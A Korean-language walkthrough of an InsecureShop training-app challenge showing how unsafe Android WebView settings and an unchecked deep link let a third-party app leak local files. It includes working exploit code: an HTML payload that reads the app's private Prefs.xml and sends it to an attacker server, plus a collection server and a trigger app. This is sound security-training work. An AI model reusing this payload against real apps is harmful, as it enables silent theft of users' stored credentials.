# [InsecureShop] 17. Insecure Webview Properties Enabled (안전하지 않은 WebView 속성으로 인한 로컬 데이터 유출)

- **취약점 유형:** Insecure Webview Properties Enabled
- **사용 도구:** JADX / BlueStacks / Android Studio / ADB / Python http.server
- **CWE:** CWE-200 (Exposure of Sensitive Information)

---

## 1. Description (문제 개요)

> Insecure Webview properties are enabled that can allow third-party apps to exfiltrate local data to remote domain.

안전하지 않은 WebView 속성(`setAllowUniversalAccessFromFileURLs(true)` 등)이 켜져 있어, `file://`로 로드된 페이지가 동일 출처 정책(SOP)을 우회할 수 있습니다. 이로써 WebView가 앱의 로컬 파일(평문 자격증명)을 읽어 원격 도메인으로 유출할 수 있습니다.

## 2. 분석 및 풀이 과정

`WebViewActivity`(및 `WebView2Activity`)가 WebView를 생성할 때 위험한 속성을 켭니다.

```java
settings.setJavaScriptEnabled(true);                 //스크립트 실행 가능
settings.setAllowUniversalAccessFromFileURLs(true);  //다른 로컬파일을 읽고 유출 가능
```

```java
android:usesCleartextTraffic="true"
```

각 설정이 공격의 어느 단계를 담당하는지:

| 설정 | 값 | 기본값 | 역할 |
| --- | --- | --- | --- |
| `setAllowUniversalAccessFromFileURLs` | true | **false** | 급소. file:// 페이지에 "만능 출처" 부여 → SOP 우회해 **로컬 파일 읽기 + 원격 전송** 동시 가능 |
| `setAllowFileAccess` | (미설정) true | targetSdk<30이면 true | targetSdk=29라 기본 on → `file://` 페이로드 **로드** 허용 |
| `setJavaScriptEnabled` | true | false | 페이로드 JS **실행** |
| `usesCleartextTraffic` (Manifest) | true | — | 평문 http **전송** 허용 |

여기에 코드 결함이 겹칩니다: `WebViewActivity`의 `/web` 경로는 인텐트의 `url` 파라미터를 **스킴 제한 없이** `loadUrl()` 합니다. 그래서 `https`뿐 아니라 `file://`도 그대로 로드되어, 공격자가 로컬 페이로드를 꽂는 입구가 됩니다.

유출 대상은 `Prefs` 클래스에서 확인됩니다. 자격증명이 **평문**으로 저장됩니다.

```java
getSharedPreferences("Prefs", 0)   // /data/data/com.insecureshop/shared_prefs/Prefs.xml
getString("username", "")          // 평문
getString("password", "")
```

> 딥링크로 `WebViewActivity`를 외부에서 여는 메커니즘(스킴·경로·검증)은 2·3·16번 풀이에서 다뤘습니다. 이 취약점은 그 입구를 통해 `file://` 페이로드를 로드시키는 데서 출발합니다.
>

**전제:** InsecureShop에 로그인해 `Prefs.xml`에 username/password가 저장된 상태로 둡니다.

**① 페이로드(evil.html) 준비 — 로컬 파일을 읽어 원격 전송**

`file://` 출처에서 실행되는 JS로, 앱 private 파일을 XHR로 읽어 공격자 서버로 전송합니다.

ATTACKER 부분에 로컬 IP주소를 입력해야 http.server에서 받아볼 수 있습니다.

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"></head>
<body>
<h3>PoC #17 - local data exfiltration</h3>
<script>
var ATTACKER = "http://<로컬IP주소>:8000/steal";
// 유출 대상: InsecureShop 평문 자격증명
var TARGET = "file:///data/data/com.insecureshop/shared_prefs/Prefs.xml";

var r = new XMLHttpRequest();
r.open("GET", TARGET, true);
r.onreadystatechange = function () {
  if (r.readyState === 4) {
    var loot = r.responseText || ("ERR status=" + r.status);
    // 원격으로 유출 (universal access 덕분에 가능)
    var out = new XMLHttpRequest();
    out.open("GET", ATTACKER + "?d=" + encodeURIComponent(loot), true);
    out.send();
    // 화면에도 표시(확인용)
    document.body.innerHTML += "<pre>" + loot.replace(/</g, "&lt;") + "</pre>";
  }
};
r.send();
</script>
</body>
</html>

```

**② 페이로드 배치**

실습에서는 ADB로 기기 내 읽기 가능 경로에 올립니다.

```bash
adb push evil.html /data/local/tmp/evil.html
```

**③ 수집 서버 실행 (공격자 측)**

```bash
python -m http.server 8000
```

**④ 트리거 — PoC 앱(무권한 타사앱)**

버튼 클릭 시 exported 딥링크로 `WebViewActivity`를 실행해 페이로드를 로드합니다. 트리거는 `startActivity` 한 번으로, 특별 권한이 필요 없습니다.

```java
[MainActivity.java]

package com.example.webviewproperties;

import android.os.Bundle;
import android.widget.Button;

import android.content.Intent;
import android.net.Uri;
import androidx.activity.EdgeToEdge;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.graphics.Insets;
import androidx.core.view.ViewCompat;
import androidx.core.view.WindowInsetsCompat;

public class MainActivity extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        EdgeToEdge.enable(this);
        setContentView(R.layout.activity_main);
        ViewCompat.setOnApplyWindowInsetsListener(findViewById(R.id.main), (v, insets) -> {
            Insets systemBars = insets.getInsets(WindowInsetsCompat.Type.systemBars());
            v.setPadding(systemBars.left, systemBars.top, systemBars.right, systemBars.bottom);
            return insets;
        });

        Button button = findViewById(R.id.button);
        button .setOnClickListener(v -> {
            Intent view = new Intent(Intent.ACTION_VIEW,
                    Uri.parse("insecureshop://com.insecureshop/web?url=file:///data/local/tmp/evil.html"));
            view.addCategory(Intent.CATEGORY_BROWSABLE);
            startActivity(view);
        });
    }
}
```

**⑤ 결과 — 유출 확인**

WebView 화면에 읽어낸 `Prefs.xml` 내용이 표시되고(로컬 읽기 성공), 공격자 `http.server`에 자격증명이 평문으로 도착합니다.

![image.png](images/image.png)

![image.png](images/image_1.png)

`d=` 값을 디코딩하면:

```xml
<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name="password">!ns3csh0p</string>
    <string name="data">file:///data/local/tmp/evil.html</string>
    <string name="productList">[{...상품 캐시...}]</string>
    <string name="username">shopuser</string>
</map>
```

→ **username=`shopuser`, password=`!ns3csh0p`** 평문 유출. 로그의 출발지 IP가 기기(`192.168.219.102`)이므로, 데이터가 기기 밖 공격자 서버로 실제 전송됐음이 확인됩니다.

## 3. Impact (파급효과)

**실제로 가능한 것 (검증한 사실)**

- WebView가 앱 private `Prefs.xml`(평문 자격증명)을 읽어 공격자 서버로 전송됨을 확인했습니다. 정적으로 `setAllowUniversalAccessFromFileURLs(true)` 확인 + 동적으로 `http.server`에 평문 username/password 수신(기기 IP 출발). → 전송 구간/저장 자격증명의 기밀성 상실.

**추가로 가능할 수 있는 것 (추측 시나리오)**

- 표적을 `Prefs.xml` 외 다른 로컬 파일(세션 토큰, 내부 DB, 캐시 등)로 확장할 수 있습니다.
- **전달 전제 제거 → 완전 자기완결 원격 공격:** 실습의 `adb push`는 랩 편의를 위한 것입니다. 실제 타사앱은 (a) 공유 저장소에 evil.html을 직접 쓰거나 (b) `ChooserActivity`(exported) 파일쓰기 취약점(7번 계열)으로 페이로드를 배치할 수 있습니다. 트리거(`startActivity` → exported `WebViewActivity`)는 **무권한으로** 가능하므로, 위장된 저권한 앱 설치 한 번 외에 사용자 동의·팝업 없이 유출이 성립합니다.
- `usesCleartextTraffic=true`로 평문 http 유출까지 허용되어 공격 표면이 넓습니다.
- 16번(SSL 검증 부재)과 조합 시 피싱·MITM으로 연계할 수 있습니다.

> 검증한 사실 : `proceed`가 아니라 **WebView 속성** 결함으로, 로컬 Prefs.xml(username=shopuser / password=!ns3csh0p)이 읽혀 공격자 서버로 **평문 전송**되는 것까지 확인했습니다.
추측한 시나리오 : 다른 로컬 파일로의 확장, ChooserActivity/공유저장소를 통한 adb 없는 자기완결 공격, 16번 연계 등이 있습니다.
>

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - `setAllowUniversalAccessFromFileURLs(true)`는 file:// 페이지의 동일 출처 정책을 무력화해, **로컬 파일 읽기와 원격 전송을 한 페이지에서** 가능하게 합니다. 급소는 이 속성 하나입니다.
    - `setAllowFileAccess`(로드) / `setJavaScriptEnabled`(실행) / `usesCleartextTraffic`(평문 전송)가 각각 공격 단계를 분담합니다.
    - WebView는 호스트 앱(InsecureShop) UID로 동작하므로 앱 자기 private 파일을 읽을 수 있고, 거기에 universal access가 더해져 유출이 완성됩니다.
    - adb(`am start` / `push`)는 실제 악성 앱의 `startActivity`·파일 배치를 대신하는 **실습 대역**입니다. 트리거는 앱이 그대로 수행 가능하며(exported), 전달만 실제로는 공유저장소/7번으로 대체됩니다.
- 풀이 과정에서 어려웠던 점
    - 전달 경로 재설계: `ChooserActivity`는 FileProvider `content://`가 아니라 **raw 파일 경로**를 기대(`Uri.fromFile(new File(uri.toString()))`)해 FileProvider 방식이 통하지 않았습니다. 실습은 `/data/local/tmp`와 딥링크로 단순화했습니다.
    - BlueStacks 외부저장소에 `adb push` 시 `fchown`이 실패하여 `/data/local/tmp` 사용으로 우회했습니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

> 참고 자료
>
> - InsecureShop 공식 저장소 (hax0rgb/InsecureShop)
> - setAllowUniversalAccessFromFileURLs / WebSettings 기본값 (Android 공식 문서)
> - 2·3·16번 취약점 풀이 (딥링크 → WebViewActivity), 7번 (ChooserActivity 파일쓰기)
> - JADX 디컴파일: WebViewActivity / WebView2Activity / util.Prefs / AndroidManifest
